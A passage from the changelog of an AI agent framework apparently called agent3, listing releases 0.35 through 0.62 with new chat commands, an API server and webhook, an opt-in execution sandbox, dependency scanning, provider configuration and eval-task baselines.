- `/fast [on|off|status]`: per-session `fast.txt`; passes `service_tier=priority` via
  provider extra_body (requires upstream support).
- `/rollback [id] [--all]`: per-turn workspace checkpoints (last 10); default skips suspected
  hand-edited files, `--all` overwrites and deletes extra files.
- `/moa <prompt>`: mixture of agents — ≥2 distinct models (AGENT3_MOA_MODELS or current +
  fallback) propose, then synthesize; multiple billed model calls; busy rejects.
- Tests: `tests/test_chatops_extra.py` 31; root suite expected 716.

## 0.62.0 (2026-12-31)

P1 reopen batch 2: `/blueprint` and `/curator`.

- `/blueprint <task>` (`/蓝图`): one model call writes an automation blueprint markdown
  (Goal/Trigger/Inputs/Steps/Tools/Validation/Failure/Risks) to
  `workspace/.agent3/blueprints/blueprint-<ts>.md` (0600); no execution; tokens recorded.
- `/curator [status|list|run]` (`/技能维护`): read-only skill inventory (workspace + user
  library + last review time), skill list, and `run` = self-review via refine_now (one model
  call). pin/unpin/restore/list-archived/pause are explicitly reported unsupported.
- Tests: `tests/test_chatops_extra.py` 27; root suite expected 712.

## 0.61.0 (2026-12-31)

Re-opened P1: fix /resume semantics and add /init, /personality, /autoprune, /discard.

- `/resume` now recalls past conversations (instead of unpausing): lists branch snapshots and
  archived conversations, supports `search <q>`, `<branch>` and `#N`; unpause is `/pause off`,
  `/unpause`, `/恢复`. Control command table updated.
- `/init [notes]`: model call scans workspace files and writes/updates `AGENTS.md` (0600,
  redacted, tokens/cost recorded).
- `/personality [name|text|none]`: per-session `workspace/PERSONALITY.md` overlay injected by
  identity_block; preset dirs supported; rebuilds agent.
- `/autoprune [on [days]|off|status]`: persists `autoprune.json` (0600); retention cleanup runs
  on next gateway boot (never deletes immediately).
- `/discard`: removes the latest interrupted-turn transcript notice row.
- Tests: `tests/test_chatops_extra.py` 25; root suite expected 709.

## 0.60.2 (2026-12-31)

Correct the P1 closure counts (13 implemented / 11 non-goals + 1 semantic conflict).

## 0.60.1 (2026-12-31)

P1 chat-command closure audit (docs only; no runtime change).

- Recorded per-command verdicts for the 12 remaining Hermes commands
  (`/moa /discard /rollback /curator /suggestions /blueprint /init /personality
  /reasoning /fast /autoprune`, and the `/resume` semantic conflict): each is either a
  Hermes-specific subsystem that does not exist in agent3 or conflicts with agent3's
  design; none are left silently pending.
- P1 command surface closed: 13 implemented commands + 11 documented non-goals (+ the `/resume` semantic conflict).
- No runtime code changes; gateway restart not required.

## 0.60.0 (2026-12-31)

`/voice` reply mode: text, voice note, or both.

- `/voice [on|off|tts|status]` (`/语音`), per-session `sessions/<dir>/voice.txt` (0600):
  `on` → `voice_only` (final reply sent as edge-tts MP3, text suppressed on success);
  `tts` → `all` (text + MP3); `off` → text only. Synthesis failure falls back to text.
- Zero model cost; edge-tts (network) only. Verified locally (real synthesis + AudioContent);
  live QQ audio delivery still needs a real-channel check.
- Tests: `tests/test_chatops_extra.py` 20; root suite expected 704.

## 0.59.0 (2026-12-31)

`/review [instructions]` — independent review of the recent work.

- One fresh, tool-less model call over the last ≤24 user/assistant messages (tool/system
  skipped; 1500 chars/message; 12k char budget); does not carry the main conversation
  context, does not write history/workspace. Reply shows findings + tokens + cost.
- Costs one model call; recorded in session usage and ledger event `review`.
- Tests: `tests/test_chatops_extra.py` 19; root suite expected 703.

## 0.58.0 (2026-12-31)

`/branch` — in-place conversation branch snapshots (QQ has one thread per chat).

- `/branch [name]` / `/branch save <name>` / `--here <name>`: snapshot current history,
  turns and usage to `sessions/<dir>/branches/<name>.json` (0600); auto names `branch-N`;
  refuses empty conversations and invalid names.
- `/branch list` · `/branch use <name>` (archives current history, restores messages/turns/
  usage, refuses while busy) · `/branch delete <name>`. Zero model cost.
- Tests: `tests/test_chatops_extra.py` 18; root suite expected 702.

## 0.57.0 (2026-12-31)

`/bg` runs a prompt in a separate background session.

- `/bg <prompt>` (`/后台`) starts an async task on `<session>:bg-N` (own history/session
  dir), acks immediately, pushes the answer back to the chat when done, and reports errors
  instead of swallowing them. Cap: 3 concurrent background sessions per process; the current
  conversation/history is untouched. Normal model usage applies.
- Tests: `tests/test_chatops_extra.py` 17; root suite expected 701.

## 0.56.0 (2026-12-31)

`/reload skills` — re-read skills and rebuild the session agent.

- `/reload` (`/重载`) supports `skills` (alias `技能`): re-overlays missing files from
  the user library, drops the cached agent/prompt snapshot for this session (next turn
  rebuilds the skills middleware), and reports visible skill names. Other subcommands say
  they are unsupported rather than pretending. Zero model cost; agent-edited skill files
  are not overwritten.
- Tests: `tests/test_chatops_extra.py` 16; root suite expected 700.

## 0.55.0 (2026-12-31)

`/footer` runtime-metadata footer, per-session opt-in.

- `/footer` (`/页脚`) `[on|off|status]`, no arg toggles; persisted at
  `sessions/<dir>/footer.txt` (0600). When on, the final reply of each turn ends with
  `🧭 <model> · <elapsed> · <prompt> in / <completion> out · ¥<turn cost> · turn N · tools N`
  (no extra model call; message history unaffected).
- Tests: `tests/test_chatops_extra.py` 15; root suite expected 699.

## 0.54.0 (2026-12-31)

`/kanban` chat command over the workspace task board (zero model cost).

- `/kanban` (`/看板`): `list [status]`, `add <title> [--priority/--status/--tags/--assignee]`,
  `show <id>`, `move <id> <status>`, `done <id>`, `comment <id> <text>`; delegates to
  `tools/kanban.py` (`<workspace>/.agent3/kanban.json`, 0600).
- Tests: `tests/test_chatops_extra.py` 14; full root suite pending commit hook (698 expected).

## 0.53.1 (2026-12-31)

Unify the test-gate reporting scope: root `pytest -q` everywhere.

- `pyproject.toml` `testpaths` already collects `tests/` + `third_party/harness2/tests`
  (626 + 70 = 696 tests); `.githooks/pre-commit` now runs `pytest -q` (not `pytest -q tests`)
  and `.github/workflows/ci.yml` runs `pytest -q --cov=agent3 ...`, so hook, CI and reports
  all use the same 696-test scope.
- AGENTS.md / README gate docs updated; `tests/test_guardrails.py` asserts both gates keep
  repo-root pytest scope.
- No runtime code changes; gateway restart not needed.

## 0.50.0 (2026-12-31)

`/busy` ephemeral message-behaviour mode for busy turns.

- `/busy [steer|queue]` (`/忙时`): default `steer` keeps implicit mid-run steering; `queue`
  sends plain busy messages into the existing per-session queue (max 10, drained after the current
  reply), while explicit `/steer` and `/queue` still work. Mode persisted per session in
  `sessions/<dir>/busy.txt` 0600; accepts aliases 排队/纠正/默认.
- `TurnEngine.busy_mode/set_busy_mode`; `Agent3Processor.handle_steering_inbound` checks the mode
  before implicit steering and acks queued messages with their position.
- Tests: `tests/test_chatops_extra.py` 13; full suite pending commit hook.

## 0.49.0 (2026-12-31)

Second P1 chat-command slice: /learn and /plan.

- `/learn <description>` (`/学习`): `core/self_review.py::learn_from_text` asks the model for
  strict JSON create/patch actions from a user description and applies them through the same
  validation/write paths and `self_review.jsonl` (trigger=learn); tokens counted in session usage.
- `/plan <request>` (`/计划`): `TurnEngine.plan_task` makes one model call for a markdown
  implementation plan (no execution/tools), saves `.agent3/plans/plan-<ts>.md` (0600) in the
  workspace, records obs `plan`/`plan_saved`, and replies with path/preview/tokens.
- Both run via `asyncio.to_thread` in the gateway pre-lock chatop handler.
- Tests: `tests/test_chatops_extra.py` 12; full suite pending commit hook.

## 0.48.0 (2026-12-31)

First P1 chat-command slice: /refine, /agents, and /pause off compatibility.

- `/refine` (`/提炼`): run the self-improvement review on demand through the same validation,
  workspace/home skill writes, `self_review.jsonl` (trigger=refine) and token accounting; the
  gateway runs it via `asyncio.to_thread`; reply includes the review notice or "no new lessons"
  and review tokens.
- `/agents` (`/tasks`, `/任务`): read-only view of active turn sessions, cron jobs, pending
  approvals and pending clarifies (gateway context).
- `/pause off` (also 关/解除/恢复) now maps to `/resume`, matching Hermes.
- Tests: `tests/test_chatops_extra.py` 10 passed; full suite pending commit hook.

## 0.47.0 (2026-12-31)

Fill the P0 chat-command gap versus Hermes (12 commands + /compress alias), all handled pre-lock
except /retry and /btw.

- `/help`, `/version`, `/context` (`/ctx`), `/title [name|clear]` (persisted to
  `sessions/<dir>/title.txt`), `/save [md|json] [name]` (under `sessions/<dir>/exports/`, 0600,
  filename whitelist), `/memory [query]` (read-only Hindsight recall), `/approvals` (read-only
  security mode + auto-approve tools), `/undo [N]` (archives/removes last N user turns, updates
  turn count, saves removed text as `/retry` draft), `/retry` (idle: rerun last user message;
  busy: refused, never treated as steering), `/queue [text|clear]` (while busy; up to 10, drained
  in order after the current reply), `/steer <text>` (explicit mid-run steering), `/btw <question>`
  (side model call, no history write, tokens counted), `/compress` alias of `/compact`.
- `TurnEngine`: `get_title/set_title/context_info/last_user_text/consume_retry_text/undo_last/
  export_session/queue_add/queue_list/queue_pop/queue_clear/side_question`.
- Gateway: pre-lock handles new chatops; `/btw` runs `side_question` via `asyncio.to_thread`;
  `/retry` runs through the normal turn path with rewritten text; queued prompts are drained and
  answered sequentially after a turn completes.
- Tests: new `tests/test_chatops_extra.py` (8); full suite 602 passed.

## 0.46.1 (2026-12-31)

Recognise `/restart` (and `/重启`) as an agent3 chat control command.

- `channels/control.py`: `RESTART_WORDS`, `ControlCommand("restart")`; `run_command` refuses
  while any turn is active (`TurnEngine.any_active()`), otherwise queues the existing
  deferred `infra.restart.request_restart` and returns the queued reply.
- `Agent3Processor.handle_control_inbound` flushes a queued restart right after the reply is
  pushed (pre-lock path bypasses the processor stream finalizer).
- Tests: 2 new cases in `tests/test_restart.py`; full suite updated.

## 0.46.0 (2026-12-31)

Post-turn self-improvement review (opt-in): model can create/patch skills after a turn and
report a notice in the reply.

- New `core/self_review.py`: strict-JSON review prompt (last messages + existing skills,
  transcript redacted/truncated), max 3 actions (`create` / `patch`), validation of skill name,
  frontmatter name matching directory, description <=60, size <=30k, credential scan, path
  containment, no symlinks, unique `old_string`; patch re-validated before writing.
- Writes both the session workspace `skills/<name>/SKILL.md` (harness fingerprint reloads the
  agent next turn) and the global user skill library `~/.agent3/skills`; logs to
  `sessions/<dir>/self_review.jsonl` and obs; review tokens counted in the turn usage/cost.
- Reply suffix on applied changes: `💾 Self-improvement review: Skill 'x' patched` (no notice
  when no actions); review errors are logged and never fail the turn.
- Disabled by default; enable with `AGENT3_SELF_REVIEW=1` or `agent3 gateway --self-review`.
  Tests: `tests/test_self_review.py` (5).

## 0.45.1 (2026-12-31)

v3 hard-tier base baseline (deepseek-flash): 6/6 passed, no headroom.

- Tokens 693,342 prompt + 32,665 completion = ¥0.8240 at (1,4)¥/M; all criteria passed on
  all six hard tasks (`evals/results/eval-v3-hard-base-20261231.json`).
- Trajectories show the model writes `scripts/*.py` and runs them with `python3` under the
  standard eval security policy, so pure multi-step computation/optimisation tasks do not
  discriminate; v3 tasks join the regression set.
- Sync `src/agent3/__init__.py` `__version__` (was left at 0.44.1 in 0.45.0).
- No runtime code changes; gateway restart not needed.

## 0.45.0 (2026-12-31)

Eval set v3 hard tier: 6 additional auto-graded tasks aimed at the capability edge (no model calls yet).

- `hard-ledger-audit` (ledger): shuffled multi-currency ledger; drop non-posted before dedupe,
  keep max seq per id, reversal references kept rows, per-row HALF_UP, abs-net account ranking.
- `stateful-inventory-replay` (data): FIFO lots with expiry spoilage, reserved pool, unmet sales.
- `multi-bug-suite` (code): NFKC/trailing-punctuation normalization, LRU get/put recency,
  exact Decimal group-by without input mutation.
- `long-context-supersession` (text): superseding DECISION/AMENDMENT log with decoy quotes,
  proposals/rejections and non-binding appendix; annual total with rebate rounding.
- `dual-machine-schedule` (planning): 10 jobs, 2 machines, eligibility/precedence/deadlines;
  exact optimum (profit 219), checker re-solves and validates feasibility.
- `dst-business-hours` (logs): America/New_York DST-aware business-minute overlaps.
- `task.json` gains optional `tier: "hard"`; `verify_tasks.py` 36/36 (empty fails, reference full marks);
  `tests/test_eval_tasks.py` asserts 36 tasks / 6 hard-tier tasks.
- No runtime code changes; gateway restart not needed.

## 0.44.1 (2026-12-31)

Eval v2 baseline run (deepseek-flash) + fix two task defects found by the baseline.

- Baseline `agent3 eval` on all 30 tasks: 2,654,788 prompt + 87,270 completion tokens = ¥3.0039 at
  (1,4)¥/M; raw 28/30.
- Both failures were task defects, not model mistakes:
  - `dedupe-precedence`: reference/checker expected R-6=4.00 though RULES.md says same timestamp+source
    keeps the later row (4.10); fixed reference + checker.
  - `decision-matrix-eval`: prompt said "JSON array of decisions" without element shape; base returned
    correct decisions as `{id, decision}` objects; clarified prompt and checker now accepts a string array
    or in-order `{id, decision}` objects.
- Regrading the existing base answer workspaces with the fixed graders: both pass -> effective base
  30/30 (no headroom: all 30 tasks are a regression set). Results recorded in
  `evals/results/eval-v2-base-20261231.json`; PLAN/README note the next step (harder v3 tier).
- No runtime code changes; tests unchanged (verify_tasks + test_eval_tasks still green).

## 0.44.0 (2026-12-31)

Eval set v2: expand from 5 to 30 auto-graded tasks (capability-edge headroom), with golden references and
zero-cost grader verification.

- `evals/tasks/` +25 new tasks (code/ledger/data/logs/text/planning/security/ops): each has task.json (domain,
  prompt), files/ (rollout inputs), check.py (JSON score) and reference/ (golden answer, not copied into the
  workspace). Added golden references for the original 5 tasks too (all 30 have reference/).
  Covering: decimal rounding & reconciliation, refund capping, unbalanced journals, multi-join net revenue,
  duplicate precedence, unit conversion, nested roll-up, duplicate savings, UTC window & Asia/Shanghai buckets,
  email-thread/invoice-line/markdown-table extraction, interval/parser/semver/multi-file/cart-tax bugfixes,
  constrained scheduling, required-node shortest path, decision matrix, deny-first policy, config precedence
  with `${VAR}` expansion (unresolved stays literal), plus planning-domain tasks for cognition contrast.
- `evals/verify_tasks.py` (new): for every task asserts schema, empty workspace fails, reference passes; prints
  per-task scores; `tasks=30 failed=0` locally (no model calls).
- `tests/test_eval_tasks.py`: enforces the 30-task count, 8-domain coverage, reference presence and the
  empty-fails/reference-passes invariant in CI.
- Docs: PLAN/REDME record the 30-task set; base 30-task baseline run (paid model calls) awaits approval.

## 0.43.0 (2026-12-31)

P3: HTTP API server (`agent3 serve`, OpenAI-compatible + native endpoints); desktop App evaluation.

- `channels/serve.py` (new): stdlib ThreadingHTTPServer `ServeApi` + `make_handler` + `serve_api`:
  `GET /health` (no auth), `GET /v1/models`, `POST /v1/chat/completions` (last user message; system
  messages folded as `[client system]` prefix; `stream:true` = SSE framing with one final content delta +
  `[DONE]`), `POST /api/turn`, `GET /api/sessions`, `GET /api/info`. Session from `X-Agent3-Session` or
  `session` field (default `serve:default`, validated). Auth: `Authorization: Bearer` or `X-Agent3-Token`
  (constant-time), non-loopback without token refuses to start. Approvals fail-closed by default; `--yes`
  explicit auto-approve; `switch.paused()` → 503; body 256KB / prompt 100k caps; 500 exposes only exception
  type name.
- `cli/api.py` + `_COMMANDS["serve"]`: flags host/port/token/output/model/security/yes/memory/harness/self-dir/
  workspace/allow-path; builds Agent3Processor and calls `serve_api`.
- Desktop App: NOT implemented (no GUI toolchain on server; TUI/web/serve/ACP cover client surfaces) —
  recorded in README/PLAN. Existing `agent3 web` remains the webapp UI.
- Tests: `tests/test_serve_api.py` 3 cases. Full suite 586 passed / 93.58%, ruff clean.
- Real probe (fake OpenAI provider + real Agent3Processor + serve_api): health 200; unauth /api/info 401;
  models local/fake; chat 200 `SERVE_REAL_OK` (model saw `hello serve`); SSE 2 chunks + [DONE];
  /api/sessions turns=2; api:probe messages.jsonl written. No gateway restart needed (CLI-only module).

## 0.42.0 (2026-12-31)

P3 advanced security: opt-in per-command kernel namespace sandbox for execute.

- `core/sandbox.py`: `AGENT3_SANDBOX=1` (or substrate `sandbox=True`) wraps every execute command in
  `unshare --user --map-root-user --mount --pid --fork --uts --ipc --net --mount-proc`; inside the
  namespace `/` is remounted read-only via `mount -o remount,bind,ro /`, workspace plus
  `AGENT3_SANDBOX_RW` (os.pathsep list) are bind-mounted rw, HOME/TMPDIR point at the workspace.
  `SandboxedShellBackend` subclasses deepagents `LocalShellBackend` overriding `_execute`; fail-closed
  `ensure_sandbox_supported()` refuses when unprivileged userns is unavailable (no silent unsandboxed run).
- `core/substrate.py`: `sandbox` field (default False) + env gate; wired as backend for non-strict modes
  (strict keeps FilesystemBackend with no shell). `cli/doctor.py`: `check_sandbox` (OK disabled / OK enabled /
  WARN if enabled but unavailable).
- Tests: `tests/test_sandbox.py` 6 cases (wrap flags/quoting/extra_rw; env helpers; fail-closed; substrate
  wiring incl strict; real namespace isolation: workspace write OK, outside/tmp write fails read-only, extra_rw
  writable, network connect_ex nonzero, host read-only read still possible; doctor check). Full suite 583
  passed / 93.69%, ruff clean.
- Real probe on host: workspace file OK; `/tmp/x_probe.txt` -> `Read-only file system` rc=2 (host file absent);
  `cat /etc/hostname` still readable; socket `connect_ex('1.1.1.1',80)=101`; doctor reports enabled.
- Honest limits documented: read-only host filesystem readable; /dev device nodes not masked; kernel exploits
  out of scope; no host firewall/nftables changes; production default off.

## 0.41.0 (2026-12-31)

P3 start: STT + video generation tools (OpenAI-compatible) and opt-in cua-driver computer_use tool.

- `tools/stt.py`: `transcribe_audio(path, language?, timeout?)` → `POST {base}/audio/transcriptions`
  multipart (≤25MB, json response `text`); settings env `AGENT3_STT_API_KEY/BASE_URL/MODEL` > provider
  `$AGENT3_STT_PROVIDER` (default openai) from the provider registry; tool returns transcript or
  `stt error: …`; key never logged.
- `tools/video.py`: `generate_video(prompt, image_url?, duration, aspect_ratio, resolution, model?, …)` →
  OpenAI-compatible async video job (`POST /videos` → poll `GET /videos/{id}` until completed/succeeded →
  download `/videos/{id}/content` or `data[].url`), saves `videos/video-*.mp4`; env
  `AGENT3_VIDEO_API_KEY/BASE_URL/MODEL/POLL_INTERVAL/TIMEOUT` > provider `$AGENT3_VIDEO_PROVIDER`;
  missing model/key actionable errors; failed status/timeout/empty content raise clearly; tool returns
  `MEDIA:<path>` or `video error: …`.
- `tools/computer_use.py`: opt-in (`AGENT3_COMPUTER_USE=1` or substrate `computer_use=True`) wrapper around
  local cua-driver `call <action> <json>` (driver: `AGENT3_CUA_DRIVER` → PATH → newest
  `~/.hermes/tools/cua-driver-*/cua-driver`); validates action names, passes `--screenshot-out-file` for
  workspace-confined screenshots (relative → workspace, traversal rejected), actionable
  `cua-driver serve` hint when daemon missing (no auto-start), timeout support; tool name `computer_use`.
- `core/substrate.py`: `stt`/`video` flags default True (tools + STT_NOTE/VIDEO_NOTE), `computer_use` default
  False (env-gated; COMPUTER_USE_NOTE). `core/security.py`: computer_use → strict DENY, standard/system ASK,
  off ALLOW.
- Tests: `tests/test_media_cua.py` 6 cases (STT fake server/payload/limits/errors/provider registry; video
  fake server payload/poll/content/url/failure/timeout/tool; computer_use fake driver contract + screenshot
  confinement + missing driver/daemon/timeout; security matrix + prompt notes); updated existing substrate
  tool-list tests with stt/video=False where they assert exact default-off lists. Full suite 577 passed /
  93.67%, ruff clean.
- Probes: real cua-driver binary discovered on host; headless (no DISPLAY, daemon down) → exact serve hint
  (live GUI actions NOT verified here); local fake endpoints → STT text and video mp4 (210 B) written.

## 0.40.0 (2026-12-31)

Operational CLI surface (P2 #3): backup/import, logs/status/usage, prompt-size, completion;
profile/worktree/checkpoints evaluation.

- `core/backup.py` (new): `create_backup` (zip + MANIFEST.json per-file sha256/size/mode + `.sha256`
  sidecar; home + optional runs; skips cache/backups/symlinks/token files unless include_secrets; archive 0600),
  `verify_archive` (archive digest + manifest + file hashes), `restore_backup` (digest verify + staged manifest
  verify + path traversal rejection + conflict refusal unless force + dry-run + secret mode 0600 + runs-dir
  mapping; runs skipped & counted when runs_dir omitted).
- `cli/ops.py` (new) + `_COMMANDS`: `backup`, `import`, `logs` (sessions/*/events.jsonl filters/json),
  `status` (version/model/switch/cron/sessions/ledger/today), `usage` (days/session/model aggregation by day/model/
  session), `prompt-size` (system prompt + history by role + goal + message + workspace files; explicit
  not-included list), `completion bash|zsh|fish`.
- Evaluation recorded: do NOT add `profile`/`worktree`/`checkpoints` — per-session isolated workspaces and
  per-session history/goal/archive already provide isolation; multi-profile adds a second credential/config
  namespace with ambiguity risk (P3).
- Tests: `tests/test_ops_cli.py` 7 cases (backup/restore roundtrip incl checksum/manifest tamper/unsafe paths/
  conflicts/force/dry-run/runs skip; include-secrets 0600 + CLI; logs filters/json/text/empty; status JSON/text;
  usage windows/buckets; prompt-size JSON/text/missing workspace; completion shells). Full suite green, ruff clean.
- Real probes (production gateway_runs read-only): status v0.39.0 model deepseek-flash cron 2 sessions 16
  turns 66 cost ¥84.3003 today 62; usage 1d = 66 turns (deepseek-flash 64, deepseek-chat 2); backup
  /root/.agent3 → 3 files 2253 B skipped a2a_token archive 0600 sidecar verified; import into temp home restored
  3 files; prompt-size real session a2a:vworldinj-probe-20261231-0349 = 15789 B (system 2099, history 13685/31
  msgs, msg 5). No gateway restart needed (CLI-only change).

## 0.39.0 (2026-12-31)

Persistent `/goal` + progress injection, `/loop` via cron, and HTTP webhook trigger (P2 #2).

- `core/turn_engine.py`: per-session goal in `sessions/<dir>/goal.json` (0600; `goal_for`, `set_goal` ≤2000
  chars, `clear_goal`, `note_goal_turn`, `goal_context`); `_exec_turn` injects `[当前目标] <text>（已持续 N 轮）`
  into the user message alongside hook context and bumps the turn counter. No goal → prompt unchanged.
- `channels/chatops.py`: `/goal` (`/目标`) show/set/clear; `/loop` (`/循环`) creates a CronJob bound to the current
  session/channel/subject via `parse_loop_arg` (pipe or schedule-prefix parsing: every/daily/once/cron5); optional
  `context` arg carries cron store + reply subject; gateway `_chatop_context` wires it for pre-lock and direct paths.
- `channels/webhook.py` (new) + `run_gateway(..., webhook=...)` + `agent3 gateway --webhook-port/--webhook-host/
  --webhook-token-file/--webhook-session`: `POST /webhook` with required bearer/X-Webhook-Token (constant-time
  compare; auto-created `~/.agent3/webhook_token` 0600; env overrides; never logged), loopback default,
  `{"prompt","session","wait"}` (≤64KB body, ≤20k prompt), 401/400/413/503-paused/500(only exception type) status
  handling, 202 for wait=false background thread, same processor/engine turn semantics (lock, ledger, approvals).
  Off by default; production systemd unchanged (no new exposed port).
- Tests: `tests/test_goal_webhook.py` 7 cases (goal persistence/0600/replace/clear; injected prompt + turn counter +
  clear; `/goal` chat replies; `/loop` parsing + CronStore + gateway pre-lock; webhook auth/validation/413/paused/
  wait=false/500; token resolution; CLI webhook flags). Full suite green, ruff clean.
- Real probes (zero model cost): fake OpenAI provider through real TurnEngine behind WebhookServer → 401
  unauthorized, 200 `WEBHOOK_REAL_OK`, model request carried `[当前目标] GOAL-XYZ`, goal turns=1, goal.json 0600;
  real ChannelManager+FakeChannel `/goal`+/loop` → cron job (qq-main:u1 / qq-main, next 08:45).

## 0.38.0 (2026-12-31)

Configurable compaction profiles + doctor visibility; deepagents summarization evaluation (P2 #1).

- `core/compaction.py`: `PROFILES` (`balanced` = existing defaults, `aggressive` 80k/4/30k/1500/60k,
  `conservative` 300k/12/120k/2500/160k) via `AGENT3_COMPACT_PROFILE`; per-field env vars still override;
  `settings()` / `describe()` / `profile_problem()`; unknown profile falls back to balanced and logs/reports a
  warning (doctor WARN, never silent). `AGENT3_COMPACT_CHARS=0` still disables compaction.
- `cli/doctor.py`: new `check_compaction()` (OK: active profile + five thresholds; WARN on unknown profile) wired
  into `run_checks`.
- `core/turn_engine.py` + `channels/chatops.py`: manual `/compact` result/reply includes the active profile.
- Evaluation (docs): deepagents 0.7.58 auto-adds `create_summarization_middleware` in `graph.py` (token-based
  trigger/keep, backend history offload, ContextOverflowError fallback). Keep the outer char-threshold compaction
  as the single primary path (persisted archive, deterministic, /compact, ~50k tokens at 150k chars); leave the
  in-graph summarization as overflow safety net; do NOT add its compact_conversation tool (avoids duplicate
  compaction). Source-read only, no dual-summary benchmark yet.
- Tests: `tests/test_compaction_profiles.py` 4 cases (defaults/env precedence/unknown fallback; should_compact under
  profiles + disable; doctor OK/WARN; manual compact reports profile). Full suite green, ruff clean.

## 0.37.0 (2026-12-31)

Security product surface (P1 #3): OSV dependency scan + approval-history review; Hermes vault/secrets/iron-proxy
evaluation.

- `core/security_scan.py` + `cli/security.py` (`agent3 security scan`): scans installed distributions or a pinned
  `--requirements` file via OSV (`/v1/querybatch` + `/v1/vulns/{id}`); cache `~/.agent3/cache/osv.json` 0600;
  `--offline` reports uncached packages as unscanned (exit 2); `--refresh`; `--fail-on any|low|medium|high|critical|none`
  (exit 1 above threshold); `--json`; never sends code/credentials.
- `core/approvals_review.py` + `cli/approvals.py` (`agent3 approvals review`): read-only aggregation of
  `kind=approval` events (manual/auto/rejected/timeout/no-channel) with `--min-count`, `--since-days`, existing
  whitelist; suggests only tools with N manual approvals and zero rejections/timeouts/no-channel; cautions tools
  with any denial; never edits config or policy, prints a manual-verification reminder.
- Evaluation recorded in README/PLAN: do NOT borrow Hermes `vault_*` (browser autofill encrypted store tied to
  Hermes profile/keychain/portal) or `secret_sources` (Bitwarden/1Password, ~2k lines + SDKs); defer
  `iron_proxy` (966-line wrapper around external TLS-intercepting egress firewall) to P3 sandbox/egress.
- Tests: `tests/test_security_approvals.py` 5 cases (requirements parsing/cache; OSV mock transport online/cache/
  offline/refresh; CLI exit codes 0/1/2 + JSON; approval aggregation/suggestions/cautions; CLI output).
- Real probes: OSV online for requests==2.25.0 + urllib3==1.26.4 → 30 findings (high=8, medium=7, unknown=15),
  offline identical from cache 0600; production approval history 16 sessions / 99 events (execute: 46 manual,
  50 auto, 3 timeouts) → no new suggestion. Full suite green, ruff clean.

## 0.36.0 (2026-12-31)

Skills discovery/install (Hermes-compatible) + static plugin validation (P1 #2).

- `core/skills.py` (new): `SKILL.md` parsing/validation (frontmatter `name` required + identifier regex,
  `description` required), `find_skill_source` (skill dir / SKILL.md / nested single skill), `iter_skills` +
  `search_skills` (AND tokens over name/description/tags/body), `install_skill` (atomic staging, land under
  frontmatter name, reject symlinks, max 200 files / 5 MB, 0644 files, `--force` replaces cleanly).
- `cli/skills.py` + `agent3 skills search|install`: sources = user library `~/.agent3/skills` + builtin
  `self/skills` + repeatable `--source` (e.g. `--source ~/.hermes/skills` reuses Hermes skills directly);
  install targets `home` (default user library) or `self` (default harness); `--json`.
- `infra/config.py`: `user_skills_dir()` (`$AGENT3_SKILLS_DIR` or `~/.agent3/skills`).
- `core/turn_engine.py`: `TurnEngine.workspace_for` overlays the user skill library into the session workspace
  `skills/` (missing files only — never overwrites built-in copies or agent edits), so an installed skill is picked
  up by new AND existing sessions on their next turn (workspace fingerprint triggers agent rebuild).
- `core/plugins.py` + `cli/plugins.py` + `agent3 plugins validate [PATH] [--json]`: static validation only (never
  executes plugin code) of `plugin/*.py` syntax, entry points (`register(api)` / `HOOKS` / `pre_tool_use` /
  `post_tool_use` / `user_prompt_submit`), literal hook event names in `api.on(...)` / `HOOKS`, and `hooks.json`
  schema (events, matcher regex, non-empty hooks list, `type=command`, command, positive timeout). A fresh workspace
  with only `plugin/README.md` warns and passes.
- Tests: `tests/test_skills_plugins.py` 7 cases (SKILL.md validation; source resolution + search; install
  atomic/overwrite/symlink guards; workspace overlay new/existing/no-overwrite; CLI search/install; plugin AST +
  hooks.json matrix; CLI validate). Full suite green, ruff clean.

## 0.35.2 (2026-12-31)

Record real DeepSeek provider probe results (docs only; no runtime code change).

- Verified `ChatLiteLLM` against real DeepSeek (`dslite/deepseek-flash` via `api_mode: litellm`,
  `litellm_prefix: deepseek`): answer `REAL_LITELLM_OK`, 7311 prompt / 74 completion tokens, ¥0.0076.
- Verified the explicit-prefix OpenAI path `deepseek/deepseek-flash` (ChatOpenAI): answer `REAL_OPENAI_OK`,
  7310 / 39 tokens, ¥0.0075. Total spend ¥0.0151 for both probes; key read from Hermes config, never logged.

## 0.35.1 (2026-12-31)

CI/test fix for the optional litellm backend.

- `tests/test_providers.py`: the two ChatLiteLLM tests now `pytest.importorskip("langchain_litellm")`, and the CLI
  test configures an OpenAI-mode provider for its `set` assertion; the missing-extra error test still runs without
  the extra. Verified locally with a blocked import: 5 passed, 2 skipped; with the extra installed: 7 passed.
- `.github/workflows/ci.yml`: installs the `providers` extra so the ChatLiteLLM contract test runs in CI too.

## 0.35.0 (2026-12-31)

Multi-provider registry + optional litellm (ChatLiteLLM) long-tail backend (P1 #1, route A).

- `core/providers.py` (new): `providers.yaml` (`~/.agent3/providers.yaml` / `$AGENT3_PROVIDERS_FILE`) merged over
  Hermes `providers:` and built-in defaults (deepseek/openai/anthropic/gemini/openrouter/moonshot/zai/groq/
  mistral/xai + aliases kimi/google/claude). Per-field precedence: `AGENT3_PROVIDER_<NAME>_{API_KEY,BASE_URL,
  API_MODE,LITELLM_PREFIX}` env > agent3 file > Hermes > builtin. `provider/model` parsing (unknown prefix stays
  a plain model id on the default provider for legacy ids containing `/`), `ResolvedModel.litellm_model`
  (`<litellm_prefix>/<model_id>`), `list_public()` without secrets, `key_hint()`, saved default model in
  `~/.agent3/config.yaml`.
- `core/llm.py`: `make_chat_model` dispatches `api_mode=openai` -> `ChatOpenAI` (existing path; DeepSeek keeps
  the legacy env/Hermes `resolve_credentials()` behaviour unless configured in providers.yaml) and
  `api_mode=litellm` -> `ChatLiteLLM` (`api_key`/`api_base`/`request_timeout`/`max_retries`, lazy optional import
  with actionable `agent3[providers]` error). Sets `LITELLM_LOCAL_MODEL_COST_MAP=True` and
  `LITELLM_DISABLE_LATEST_RELEASE_CHECK=True`. `price_for_model` / `cost_cny`: provider `price_cny` > built-in
  CNY table > litellm local cost map (USD->CNY via `AGENT3_USD_CNY`, estimate) > legacy default; `provider_for_model`.
- `infra/config.py`: `default_model()` precedence `AGENT3_MODEL` > `~/.agent3/config.yaml` `model:` > deepseek-flash.
- `cli/model.py` + `agent3 model`: `list [--json]`, `show`, `set <provider/model>` (validates provider, litellm
  extra and credentials; persists 0600, warns when `AGENT3_MODEL` overrides).
- `infra/ledger.py` + `core/turn_engine.py`: ledger rows carry `provider` alongside `model`.
- `pyproject.toml`: optional extra `providers = ["litellm>=1.116,<2", "langchain-litellm>=0.12,<0.13"]`.
- Tests: `tests/test_providers.py` 6 cases incl. a real `ChatLiteLLM` contract against a local fake
